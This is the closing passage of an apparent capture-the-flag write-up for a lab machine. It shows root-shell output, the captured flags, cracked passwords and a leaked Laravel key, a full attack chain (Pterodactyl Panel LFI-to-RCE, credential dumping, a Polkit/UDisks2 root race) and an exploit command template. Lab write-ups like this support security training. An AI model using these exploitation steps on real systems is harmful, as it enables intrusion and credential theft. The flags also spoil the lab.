[*] Starting Background Trigger (Wait 2s)...
[*] Starting Foreground Catcher...
[*] HOLD TIGHT. ROOT SHELL INCOMING.
[*] Sniper started. Waiting for ANY loop mount...
[*] (BG) Setting up loop device...
[*] (BG) Triggering Resize on /org/freedesktop/UDisks2/block_devices/loop2...

[!!!] HIT! Mounted at: /tmp/blockdev.B9RTK3
pterodactyl:/tmp # whoami
root
```

**Race condition won on first attempt.**

---

## 16. Root Flag

```bash
pterodactyl:/tmp # cd /root
pterodactyl:/root # cat root.txt
7d5ce6733bebb8ed86e5bb1bdd1c60f1
```

**Root flag: `7d5ce6733bebb8ed86e5bb1bdd1c60f1`**

---

## Attack Chain Diagram (Complete)

```
[Attacker 10.10.15.62]
    │
    ├─1─► Nmap scan → Ports 22 (SSH/OpenSSH 9.6), 80 (HTTP→pterodactyl.htb/nginx 1.21.5)
    │
    ├─2─► Web enum → dirsearch → /changelog.txt, /phpinfo.php, /Public/
    │       ├─► changelog.txt → MonitorLand site, Pterodactyl Panel v1.11.10
    │       │                   play.pterodactyl.htb subdomain, PHP-PEAR enabled
    │       └─► Vhost discovery → panel.pterodactyl.htb (200 OK, Pterodactyl Panel)
    │
    ├─3─► phpinfo.php → PHP misconfiguration stack
    │       ├─► register_argc_argv=On, cgi.fix_pathinfo=On
    │       ├─► open_basedir=none, file_uploads=On, upload_tmp_dir=/tmp
    │       ├─► session.upload_progress.enabled=On
    │       └─► include_path: .:/usr/share/php8:/usr/share/php/PEAR  ← pearcmd.php reachable
    │
    ├─4─► CVE-2025-49132 — Unauthenticated LFI on panel.pterodactyl.htb
    │       └─► /locales/locale.json?locale=TRAVERSAL&namespace=FILE.php
    │           ├─► Config dump → DB: pterodactyl:PteraPanel, APP_KEY leaked
    │           └─► RCE via pearcmd.php (--pear-dir /usr/share/php/PEAR)
    │               └─► whoami → wwwrun (uid=474)
    │
    ├─5─► RCE as wwwrun → reverse shell + LSE enumeration
    │       ├─► Users: headmonitor (uid=1001), phileasfogg3 (uid=1002)
    │       ├─► Polkit present (polkitd:478 in /etc/group)
    │       └─► /home readable, MySQL:3306 + Redis:6379 on localhost
    │
    ├─6─► /var/www/pterodactyl/.env → DB: pterodactyl:PteraPanel
    │
    ├─7─► MySQL interactive dump → users table
    │       ├─► headmonitor hash: $2y$10$3WJht3/5...X5gD2 (root_admin=1)
    │       └─► phileasfogg3 hash: $2y$10$PwO0TB...C9Pi
    │
    ├─8─► user.txt → f55658f95921116d0ebc56f9933b14ec  ✓ USER FLAG
    │       └─► /home/phileasfogg3/user.txt (world-readable)
    │
    ├─9─► hashcat -m 3200 + rockyou → phileasfogg3:!QAZ2wsx cracked
    │
    ├─10─► SSH as phileasfogg3 → sudo (ALL) ALL but targetpw blocks it
    │
    ├─11─► CVE-2025-6018 — ~/.pam_environment XDG_SEAT=seat0 XDG_VTNR=1
    │        └─► Re-login → Polkit allow_active=YES
    │
    ├─12─► CVE-2025-6019 — UDisks2 Filesystem.Check nosuid race
    │        ├─► Build: rootbash (SUID C wrapper) in XFS image + catcher binary
    │        ├─► Transfer via gzip (400MB → 775KB)
    │        └─► Race win → rootbash -p → root shell
    │
    └─13─► root.txt → 7d5ce6733bebb8ed86e5bb1bdd1c60f1  ✓ ROOT FLAG
```

---

## Credentials Summary

| Service | Username | Password / Hash | Status |
|---------|----------|-----------------|--------|
| MySQL (panel DB) | `pterodactyl` | `PteraPanel` | Confirmed working |
| Pterodactyl Panel | `headmonitor` | `$2y$10$3WJht3/5GOQmOXdljPbAJet2C6tHP4QoORy1PSj59qJrU0gdX5gD2` | Hash — not cracked (not in rockyou) |
| Pterodactyl Panel / SSH | `phileasfogg3` | `!QAZ2wsx` | **CRACKED** ✓ — SSH confirmed |
| Laravel | APP_KEY | `base64:UaThTPQnUjrrK61o+Luk7P9o4hM+gl4UiMJqcbTSThY=` | Can be used for CVE-2018-15133 deserialization |
| SSH (tested) | `headmonitor` | `PteraPanel` | **Failed** — not reused |
| SSH (tested) | `phileasfogg3` | `PteraPanel` | **Failed** — not reused |
| SSH | `phileasfogg3` | `!QAZ2wsx` | **Confirmed working** ✓ |

---

## Key Technical Details

### Attacker Machine
- **IP:** `10.10.15.62`
- **Listener port used:** `4444`

### Target
- **IP:** `10.129.3.114` (final / resumed from 10.129.3.32)
- **Panel vhost:** `panel.pterodactyl.htb`
- **PEAR path (confirmed working):** `/usr/share/php/PEAR`
- **PHP-FPM user:** `wwwrun` (uid=474)
- **Webroot (main site):** `/var/www/html` (root-owned, not writable by wwwrun)
- **App root:** `/var/www/pterodactyl/` (.env contains DB creds)

### Exploit Files
- **CVE-2025-49132 exploit:** `~/htb/CVE-2025-49132/exploit.py`
- **Hash file:** `/tmp/hashes.txt`

### RCE Command Template

```bash
# Single command execution (works for output without / chars):
python3 ~/htb/CVE-2025-49132/exploit.py http://panel.pterodactyl.htb \
  --rce-cmd "COMMAND_HERE" \
  --pear-dir /usr/share/php/PEAR

# Multi-line / complex output → use the 2-stage PHP PDO file technique (see §7)
```

### Important Limitations of the Exploit's Output Extraction

The `_extract_rce_output()` in `exploit.py` uses regex `r'namespace=pearcmd&/(.*?)/pear/php'` to extract output from the PEAR config format. **This regex breaks when command output contains `/` characters** (e.g. file paths, bcrypt hashes). For such commands use the PHP PDO file technique described in §7 above.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning & service fingerprinting |
| `dirsearch` | Web directory brute force |
| `curl` | HTTP requests, vhost enumeration |
| `exploit.py` (CVE-2025-49132) | Unauthenticated LFI + pearcmd RCE on Pterodactyl Panel ≤1.11.10 |
| `python3 + requests` | Custom PHP PDO file write & LFI read for MySQL dump |
| `nc` | Reverse shell listener |
| `hashcat` | Crack bcrypt hashes (mode 3200) — phileasfogg3:!QAZ2wsx |
| `sshpass` | Test SSH password reuse |
| `lse.sh` | Linux Smart Enumeration — automated privesc checker |
| `mysql` / `mariadb` | Interactive MySQL session for credential dumping |
| `gzip` | Compress XFS image for fast transfer (400MB → 775KB) |
| `build_poc.sh` (CVE-2025-6018-6019-PoC) | Compile SUID rootbash + XFS image + catcher binary |
| `exploit.sh` + `catcher` (CVE-2025-6018-6019-PoC) | PAM bypass + udisks2 nosuid race → root |

---

## References

- **CVE-2025-49132**: Pterodactyl Panel ≤1.11.10 Unauthenticated LFI to RCE
  - https://github.com/YoyoChaud/CVE-2025-49132
  - https://github.com/malw0re/CVE-2025-49132---Pterodactyl-RCE-HTB-Season-10-
  - https://nvd.nist.gov/vuln/detail/cve-2025-49132
- **CVE-2025-6018 + CVE-2025-6019**: UDisks2/libblockdev Polkit LPE chain
  - https://github.com/MichaelVenturella/CVE-2025-6018-6019-PoC
  - https://github.com/DesertDemons/CVE-2025-6018-6019
  - https://blog.securelayer7.net/cve-2025-6019-local-privilege-escalation/
- **LSE — Linux Smart Enumeration**: https://github.com/diego-treitos/linux-smart-enumeration
- **pearcmd.php RCE technique**: https://swarm.ptsecurity.com/
- **HackTricks — LFI**: https://book.hacktricks.xyz/pentesting-web/file-inclusion
- **HackTricks — Sudo targetpw**: https://book.hacktricks.xyz/linux-hardening/privilege-escalation#sudo
- **Pterodactyl Panel**: https://pterodactyl.io/
- **Laravel .env security**: https://laravel.com/docs/11.x/configuration#environment-configuration

---

## Hashcat Results

| Hash | Password |
|------|----------|
| `$2y$10$PwO0TBZA8hLB6nuSsxRqoOuXuGi3I4AVVN2IgE7mZJLzky1vGC9Pi` | `!QAZ2wsx` |

**phileasfogg3 cracked password: `!QAZ2wsx`**

SSH command to use when resuming:
```bash
ssh phileasfogg3@10.129.3.32
# password: !QAZ2wsx
```
